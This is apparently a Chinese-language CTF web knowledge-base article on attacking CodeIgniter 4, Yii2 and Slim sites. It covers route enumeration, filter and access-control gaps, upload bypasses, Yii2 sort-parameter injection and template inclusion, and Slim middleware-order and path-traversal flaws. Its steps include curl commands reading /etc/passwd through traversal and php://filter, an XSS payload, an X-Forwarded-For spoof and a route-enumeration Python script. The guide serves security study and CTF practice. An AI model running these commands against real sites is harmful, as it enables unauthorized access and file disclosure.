---
title: CTF Web - CodeIgniter 4 / Yii2 / Slim 路由与注入
categories: ["web"]
topics:
  - CodeIgniter4 路由与 Filters
  - CodeIgniter4 上传校验
  - Yii2 属性注入与 GridView
  - Yii2 反序列化
  - Slim 中间件顺序
  - Slim 路由正则与路径判断
signals:
  - ci_session
  - CodeIgniter
  - Yii Framework
  - "-csrf"
  - Slim Application Error
  - Method Not Allowed
load_when: 目标为 CodeIgniter 4 / Yii2 / Slim 站点，需要判断路由形态、鉴权中间件是否漏配、或利用 DataProvider 排序与 Slim 中间件顺序时。
---

# CTF Web - CodeIgniter 4 / Yii2 / Slim 路由与注入

> **适用版本**: CodeIgniter 4.0–4.6.x、Yii 2.0.0–2.0.5x、Slim 4.x（兼容提及 Slim 3）
> **最后更新**: 2026-12-06
> **覆盖**: 三框架指纹、CI4 自动路由/`_remap`/Filters 漏配/上传、Yii2 `sort` 属性注入与模板路径、Slim 中间件 LIFO 与 `{param:.*}`
> **边界**: PHP 通用绕过见 `knowledge/web-php-tricks.md`；反序列化 POP 链见 `knowledge/web-deserialization.md`
> **参考**: 三框架官方文档与 GitHub Security Advisory 共 9 条，见文末

---

## 识别与 Triage

三个框架的"答题入口"完全不同：CI4 看 `autoRoute` 与 Filters，Yii2 看 `ActiveDataProvider` 与 `behaviors`，Slim 看中间件注册顺序。

1. CI4：`Set-Cookie: ci_session=...`（默认 Cookie 名）、入口 `/index.php/<controller>/<method>`、`writable/` 可读、错误页带 `CodeIgniter\` 命名空间与 `SYSTEMPATH` 常量。
2. Yii2：`/index.php?r=site/index` 能通 → `enablePrettyUrl=false`；页面 footer 有 `Yii Framework`、`_csrf` 隐藏域、`/assets/<hash>/`；`YII_DEBUG` 开启时 `/debug/default/view` 可用。
3. Slim：`/index.php/hello/name` 与 `/{param}` 风格路由；异常页 `Slim Application Error` + `Slim\Exception\`；404 与 **405 `Method Not Allowed`** 可区分有效路由。
4. 版本线索：`composer.json`/`composer.lock`、`/vendor/`、`/CHANGELOG.md`、CI4 `/spark`、Yii2 `Yii::getVersion()` 出现在调试栏。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `ci_session` + `/index.php/x/y` 通 | CI4 且 autoRoute 可能开着 | 枚举控制器，查 Filters 漏配 |
| `?r=site/index` 200、`/site/index` 404 | Yii2 未开 prettyUrl | 所有请求带 `?r=` |
| 同路径换方法返回 405 且带 `Allow` | Slim 路由存在 | 用 405 枚举方法再打 |
| `/debug/default/view?tag=` 有内容 | Yii2 调试模块暴露 | 直接读请求/配置/DB |

---

## 核心知识点

### CodeIgniter 4：路由与自动路由

- 定义路由：`$routes->get('news/(:segment)', 'News::view/$1')`、`(:any)`、`(:num)`、`(:alpha)`；`$1` 引用捕获组。
- 自动路由：`Config\Routes::$autoRoute = true` 时 `/index.php/blog/view/1` 直接映射 `Blog::view(1)`；4.2+ 新项目默认 `false`，**老项目与题境常为 true**。
- `_remap`：控制器里 `public function _remap($method, $params = [])` 接管所有方法分发，`$method` 来自 URL 且无白名单时等于任意方法调用。
- 路由变量：`/product/(:num)` 的捕获值进 `$this->request->getGet()` 之外的 `$params`，若直接拼 SQL 就是注入点。

### CodeIgniter 4：Filters 漏配与参数来源

- 全局：`Config\Filters::$globals['before'] = ['csrf' => ['except' => ['api/*']]]`；别名 `$filters->aliases['auth'] = AuthFilter::class`。
- 路由级：`$routes->get('admin', 'Admin::index', ['filter' => 'auth'])`。
- 漏配模式：全局只挂 `csrf`，新增控制器未加 `auth`；或 `except` 写成 `['admin*']` 把整片放过；或 `$globals['before']` 用了 `['auth' => ['except' => ['*']]]`。
- `$this->request->getVar('id')` 会按 `Config\App::$uriProtocol` 与来源顺序合并 GET/POST/JSON，与 `$_GET` **不等价**：同一参数名在 body 与 query 同时出现时以谁为准取决于 CI4 版本，白名单若校验 `$_GET` 而业务读 `getVar()` 即可绕过。
- `getGet()`/`getPost()`/`getJSON()` 分开取值，`getVar('x', 'post')` 可指定来源；攻击者用 `Content-Type: application/json` 让 `getVar` 读到 body。

### CodeIgniter 4：上传校验

- `$file->isValid()` 只看 PHP 上传错误码；`getClientMimeType()` 来自请求头 **可伪造**；`getMimeType()` 走 finfo 检测真实类型但可被 polyglot 骗过。
- 校验规则：`is_image`、`mime_in[file,image/png]`、`ext_in[file,php]`、`max_size`；只写 `is_image` 时 `.php` 只要含 GIF 头就能过。
- 落地：`$file->move(WRITEPATH.'uploads', $newName)`；`$file->getClientName()` 原样返回客户端文件名（含 `../`、`.htaccess`），若直接拼路径即穿越。
- `writable/` 目录默认 777 且不在 webroot 内；webroot 配成项目根时 `/writable/uploads/x.php` 可直接执行。

### CodeIgniter 4：配置与目录

- `app/Config/Paths.php` 定义 `$systemDirectory`、`$appDirectory`、`$writableDirectory`，部署时常被改成绝对路径 → 报错页泄露服务器路径。
- `Config\App::$baseURL`、`$indexPage = 'index.php'`、`$uriProtocol = 'REQUEST_URI'`：决定 URL 里是否必须带 `index.php`；debugbar 数据落在 `writable/debugbar/`。

### Yii2：属性注入与排序注入

- 入口：`/index.php?r=controller/action`；`Yii::$app->request->get('id')`、`->post()`、`->getBodyParams()`（JSON）。
- `ActiveDataProvider`：`new ActiveDataProvider(['query' => $q, 'sort' => ['attributes' => ['id','name']]])`；若只写 `'sort' => true` 或不写，默认属性集是 `$model->attributes()`，于是 `?sort=password`、`?sort=-created_at` 能按未展示列排序。
- `Sort::load()` 读 `sort` 参数，属性名不存在则忽略，存在则拼进 `ORDER BY` —— 布尔/时间盲注的典型入口（`sort=(case when ... then password else id end)` 需按版本验证）。
- `GridView` 的 `filterModel` 会把 `$searchModel->load(Yii::$app->request->queryParams)` 整体灌入模型，`activeFormName` 不匹配时也可能触发 mass assignment。
- `yii\base\Component::__get/__set` 走 `getXxx()/setXxx()`，`__call` 走 behaviors；`Yii::$app->request->get()` 这类调用不经过控制器鉴权。

### Yii2：模板路径与 behaviors 漏配

- `Yii::$app->view->renderFile($path, $params)` 直接 `include` 任意 PHP 文件；若 `$path` 来自参数即本地文件包含，配合上传/日志可 RCE。
- `render()` 会在 `@app/views` 下按 `$view` 找文件；`$view` 含 `../` 时部分版本未规范化 → 越出视图目录（需按版本验证）。
- `behaviors()` 漏配：`AccessControl` 的 `only` 漏了 action、`rules` 里 `actions` 拼错、或 `'allow' => true, 'roles' => ['?']` 把游客放过；`actions()` 少写一个 action 等于公开。
- `Yii::$app->user->isGuest` 只在 `AccessControl` 被正确挂载时生效，别把页面上"未登录"当鉴权。

### Yii2：反序列化与调试

- CVE-2020-15148（< 2.0.38）：应用对攻击者输入调用 `unserialize()`，POP 链利用 `yii\` 命名空间类 → RCE；修复 commit `9abccb96d7c5ddb569f92d1a748f50ee9b3e2b99`。
- `YII_DEBUG=true` + `yii\debug\Module` 时 `/debug/default/view?tag=<hash>` 可看请求体、SQL、配置、`$_SERVER`。
- 日志：`runtime/logs/app.log`，Yii2 会把异常栈与 SQL 写进去。

### Slim：中间件 LIFO

- `$app->add($mw)` 把中间件压栈，执行顺序是 **后加的先执行**（LIFO）：`add(A)` 再 `add(B)` → `B` 在外层、`A` 在内层，最终 `B` 先看到请求。
- 因此"先注册鉴权、后注册路由组中间件"会让鉴权最后执行；若内层中间件直接输出并 `return $response`（不 `$handler->handle()`），鉴权根本不会跑。
- 顺序正确写法：鉴权要能拦住所有请求，必须**最后 add**（或挂在路由组上），并且必须调用 `$handler->handle($request)`。
- `addErrorMiddleware($displayErrorDetails)` 为 `true` 时泄露栈；`$app->addBodyParsingMiddleware()` 缺失则 `getParsedBody()` 为空。

### Slim：路由正则与路径判断

- `$app->get('/user/{id:[0-9]+}', ...)` 把正则写进占位符；`{path:.*}` 是贪婪匹配，能吞掉 `/` 与 `..`。
- 危险写法：`/files/{path:.*}` + `readfile($dir . $path)` → 目录穿越；`{slug}` 默认只匹配单段（不含 `/`），`{slug:.*}` 则不限。
- `getPathInfo()` 返回去掉 basePath 后的路径；`getUri()->getPath()` 返回原始 path。白名单若比对 `getUri()`，加 `/index.php/` 前缀或 `//`、`%2e%2e` 就可能绕过。
- 404 vs 405：Slim 对"路径存在但方法不匹配"返回 `405 Method Not Allowed` + `Allow: GET, POST`，可用来枚举路由；`OPTIONS` 也常被放行。

---

## 攻击链与解题流程

### Step 1: 指纹与框架判定

**目的**: 确认是三者中的哪一个、哪个版本区间，避免用错 payload。

**命令**:

```bash
curl -si 'http://T/' | grep -iE 'set-cookie|server|x-powered-by'
curl -s  'http://T/index.php?r=site/index' -o /dev/null -w 'yii:%{http_code}\n'
curl -s  'http://T/index.php/home/index'    -o /dev/null -w 'ci4:%{http_code}\n'
curl -s  'http://T/composer.json' | head -c 300
```

**失败分支**:
- 全部 404 → 入口在子目录，试 `/public/index.php`、`/app.php`、`/web/index.php`。
- `composer.json` 403 → 试 `/vendor/composer/installed.json`、`/CHANGELOG.md`。
- 只有 500 → 开 debug 前先看异常页命名空间（`CodeIgniter\` / `yii\` / `Slim\`）。

### Step 2: CI4 路由枚举与 `_remap`

**目的**: 找到未受保护控制器，或落到 `_remap` 的可控方法分发。

**命令**:

```bash
for c in home index admin user api; do
  for m in index list view show; do
    printf '%-30s %s\n' "/$c/$m" "$(curl -s -o /dev/null -w '%{http_code}' "http://T/index.php/$c/$m")"
  done
done
curl -s 'http://T/index.php/admin/anything?x=1'
```

**失败分支**:
- 全部 404 且首页正常 → `autoRoute=false`，回 Step 1 从页面链接里抠真实路由。
- 200 但内容为登录页 → 控制器存在、Filters 生效，转 Step 3 找 `except` 漏配。
- `_remap` 报 `Invalid method` → 方法名被白名单挡了，试 `__call` 或大小写变体。

### Step 3: CI4 Filters 漏配与参数来源覆盖

**目的**: 让过滤器"看不见"的真实参数被业务读到，或找到 `except` 覆盖的空档。

**命令**:

```bash
# 参数来源覆盖：query 放干净值，body 放脏值
curl -s 'http://T/index.php/search?q=safe' -H 'Content-Type: application/json' \
     --data '{"q":"<script>alert(1)</script>"}'
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/index.php/api'
```

**失败分支**:
- 两个来源都过滤 → 看 `Config\Security::$csrfProtection` 与 `$tokenRandomize`，改打 CSRF 缺失。
- API 路径 404 → `$routes->group('api', ...)` 前缀可能是 `/v1/api`。

### Step 4: Yii2 排序注入与调试信息

**目的**: 用 `sort` 参数注入 `ORDER BY`，或直接读 debug 面板拿 SQL/配置。

**命令**:

```bash
curl -s 'http://T/index.php?r=user/index&sort=password' | head -c 300
curl -s 'http://T/index.php?r=user/index&sort=-password'
curl -s 'http://T/index.php?r=debug/default/view' | grep -oE 'tag=[a-f0-9]+' | head
```

**失败分支**:
- 排序无效 → `sort` 属性被 `attributes` 白名单限制，改试 `?sort[id]=1` 数组形式。
- debug 404 → 模块未开或路径是 `/debug/default/toolbar`，试 `YII_DEBUG` 迹象（`runtime/logs`）。
- 有 WAF → 用 `sort=password` 只观察顺序变化做布尔判断，不发函数。

### Step 5: Yii2 模板路径与 behaviors

**目的**: 把 `renderFile` 的可控路径变成包含，或找到漏挂 AccessControl 的 action。

**命令**:

```bash
curl -s "http://T/index.php?r=site/page&view=../../../../etc/passwd"
curl -s "http://T/index.php?r=site/page&view=../../runtime/logs/app.log"
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/index.php?r=admin/index'
```

**失败分支**:
- 报 `View not found` → 路径被 `@app/views` 前缀拼接，试多层 `../`。
- 只回显空白 → 目标文件是 PHP 会被执行，改 `php://filter/convert.base64-encode/resource=...`。
- `admin/index` 302 到登录 → AccessControl 生效，转 Step 6 找未覆盖 action。

### Step 6: Slim 中间件顺序与路由正则

**目的**: 利用 LIFO 让鉴权不执行，或用 `{path:.*}` 做目录穿越。

**命令**:

```bash
curl -s -D- 'http://T/index.php/admin' -o /dev/null | grep -i '^HTTP\|^allow'
curl -s -X POST 'http://T/index.php/admin' -H 'X-Forwarded-For: 127.0.0.1' -o /dev/null -w '%{http_code}\n'
curl -s 'http://T/index.php/files/..%2f..%2f..%2fetc%2fpasswd'
```

**失败分支**:
- 405 带 `Allow` → 路由存在但方法错，按 `Allow` 换方法再试。
- 穿越被拦 → `getPathInfo()` 规范化了，改用双编码 `%252e%252e` 或 `/files/a/../../`。
- 加 `X-Forwarded-For` 无效 → 鉴权按 session，转去 CI4/Yii2 的越权路线。

---

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|------|----------|------|
| CI4 autoRoute | `Config\Routes::$autoRoute = true` | `/index.php/<ctrl>/<method>/<args>` 直连，无需定义路由 |
| CI4 `_remap` | 控制器实现 `_remap` | `$method` 来自 URL，无白名单即任意方法 |
| CI4 Filter `except` | `$globals['before']` 带 `except` | `except => ['admin*']`、`['*']` 直接把鉴权放过 |
| CI4 参数来源覆盖 | 白名单校验 `$_GET`、业务读 `getVar()` | 同参数放进 JSON body 或 `multipart` |
| CI4 上传伪造 | 只校验 `is_image`/`ext_in` | GIF 头 + `.php` 后缀，或 `getClientName()` 带 `../` |
| CI4 CLI 路由 | < 4.1.9 | `CVE-2022-24711`：HTTP 请求触发 CLI 路由 |
| Yii2 sort 注入 | `ActiveDataProvider` 未限制 `attributes` | `?sort=password`、`?sort=-created_at` 盲注 |
| Yii2 模板包含 | `renderFile($userPath)` | `view=../../..`，配合日志/上传 RCE |
| Yii2 behaviors 漏配 | `only`/`rules` 写错 | 逐个 action 试 200，找漏挂的 |
| Yii2 反序列化 | < 2.0.38 且应用 `unserialize` 输入 | `CVE-2020-15148`，`yii\` 链 |
| Slim 中间件 LIFO | `add()` 顺序错 | 鉴权必须最后 add 且必须 `handle()` |
| Slim 贪婪正则 | `{path:.*}` | 吞 `/` 与 `..`，直达穿越；405+`Allow` 可枚举方法 |

---

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|------|------|------|
| Python | 3.10+ | 指纹与路由枚举 |
| requests | 2.31+ | 会话与 JSON body |
| ffuf | 2.x | 控制器/action 字典爆破 |
| git | 2.40+ | 拉官方仓库比对补丁 |

### 三框架指纹与路由枚举

```python
#!/usr/bin/env python3
# framework_probe.py —— 判定 CI4 / Yii2 / Slim 并枚举可达路由
import sys, requests

BASE = sys.argv[1].rstrip('/')
S = requests.Session()
S.headers['User-Agent'] = 'Mozilla/5.0'
TIMEOUT = 8

def code(path):
    try:
        return S.get(f'{BASE}{path}', timeout=TIMEOUT, allow_redirects=False).status_code
    except Exception:
        return -1

def fingerprint():
    hit = {}
    r = S.get(BASE + '/', timeout=TIMEOUT)
    hit['ci_session_cookie'] = 'ci_session' in str(r.cookies)
    hit['yii_r_route'] = code('/index.php?r=site/index') in (200, 302)
    hit['ci4_route'] = code('/index.php/home/index') == 200
    hit['slim_405'] = code('/index.php/') in (200, 404, 405)
    hit['composer'] = code('/composer.json') == 200
    body = r.text
    hit['ns_ci4'] = 'CodeIgniter\\' in body
    hit['ns_yii'] = 'Yii Framework' in body or 'yii\\' in body
    hit['ns_slim'] = 'Slim\\' in body or 'Slim Application Error' in body
    return hit

def enumerate(controllers, methods):
    for c in controllers:
        for m in methods:
            p = f'/index.php/{c}/{m}'
            st = code(p)
            if st not in (404, -1):
                print(f'[+] {p} -> {st}')

if __name__ == '__main__':
    for k, v in fingerprint().items():
        print(f'{k:20} {v}')
    enumerate(['home', 'index', 'admin', 'user', 'api', 'site'], ['index', 'list', 'view', 'show', 'create'])
```

---

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|--------|------|----------|
| 把 `?r=` 当唯一入口 | 带 prettyUrl 的站上 404 | 两种形态都试：`/index.php?r=x/y` 与 `/x/y` |
| 以为 CI4 默认 autoRoute | 枚举全 404 | 看 `app/Config/Routes.php` 或首页链接里的真实路径 |
| 校验 `$_GET` 就等于过滤了 | XSS/注入 payload 仍生效 | 同参数分别塞 query 与 JSON body |
| 把 `getClientMimeType()` 当真实类型 | 上传 `image/png` 头过校验 | 业务里改成 `getMimeType()` 才算安全 |
| Yii2 `sort` 无效就放弃 | 排序不变 | 用 `sort=-id` 看顺序是否反转，确认参数被消费 |
| 认为 302 就等于有鉴权 | 未登录也能读到数据 | 抓 302 后的响应体，看是否只跳登录页 |
| Slim 中间件顺序想反 | 加了鉴权仍越权 | 记住 LIFO：后 add 的先执行 |
| 用 `getUri()` 判断路径 | 前缀/双斜杠绕过 | 对比 `getPathInfo()` 结果 |
| 上传落地点猜错 | `/uploads/x.php` 404 | 看 `WRITEPATH`、`app/Config/Paths.php` 返回值 |
| 直接对 `composer.json` 死磕 | 403 | 换 `/vendor/composer/installed.json` |

---

## 进阶方向

1. **CI4 版本定档**：`CVE-2023-32692`（< 4.3.5，Validation 占位符任意代码执行）、`CVE-2022-24711`（< 4.1.9，HTTP 触发 CLI 路由）、`CVE-2022-21647`（< 4.1.6，`old()` 反序列化）、`CVE-2022-21715`（< 4.1.8，`API\ResponseTrait` XSS 配 autoRoute）。
2. **CI4 Model 注入**：`$this->where('id', $id)` 安全，`$this->where("id=$id")` 不安全；`$builder->orderBy($userInput)` 与 TP 的 `order` 同源。
3. **Yii2 全链**：`renderFile` 包含 → 日志投毒 → RCE；`unserialize` 落点配合 `yii\db\` 链。
4. **Slim 组合拳**：`{path:.*}` 穿越 + `addErrorMiddleware(true)` 栈泄露 + PSR-7 `getUploadedFiles()` 落地。
5. **通用**：三框架都吃 `X-Forwarded-For`/`X-Real-IP` 做 IP 白名单，绕过优先于注入；404/异常页回显的绝对路径（CI4 `SYSTEMPATH`/`WRITEPATH`、Yii2 `@app` 别名、Slim 栈）直接决定落地点。

---

## 参考来源

- CodeIgniter 4 路由文档: https://codeigniter.com/user_guide/incoming/routing.html （访问于 2026-12-06）
- CodeIgniter 4 Filters 文档: https://codeigniter.com/user_guide/incoming/filters.html （访问于 2026-12-06）
- CodeIgniter 4 上传文件类: https://codeigniter.com/user_guide/libraries/uploaded_files.html （访问于 2026-12-06）
- CodeIgniter4 安全公告 GHSA-m6m8-6gq8-c9fj（CVE-2023-32692）: https://github.com/codeigniter4/CodeIgniter4/security/advisories/GHSA-m6m8-6gq8-c9fj （访问于 2026-12-06）
- Yii2 Data Provider 指南: https://www.yiiframework.com/doc/guide/2.0/en/output-data-providers （访问于 2026-12-06）
- Yii2 `yii\data\Sort` API: https://www.yiiframework.com/doc/api/2.0/yii-data-sort （访问于 2026-12-06）
- Yii2 安全公告 GHSA-699q-wcff-g9mj（CVE-2020-15148）: https://github.com/yiisoft/yii2/security/advisories/GHSA-699q-wcff-g9mj （访问于 2026-12-06）
- Slim 4 中间件文档: https://www.slimframework.com/docs/v4/concepts/middleware.html （访问于 2026-12-06）
- Slim 4 路由文档: https://www.slimframework.com/docs/v4/objects/routing.html （访问于 2026-12-06）
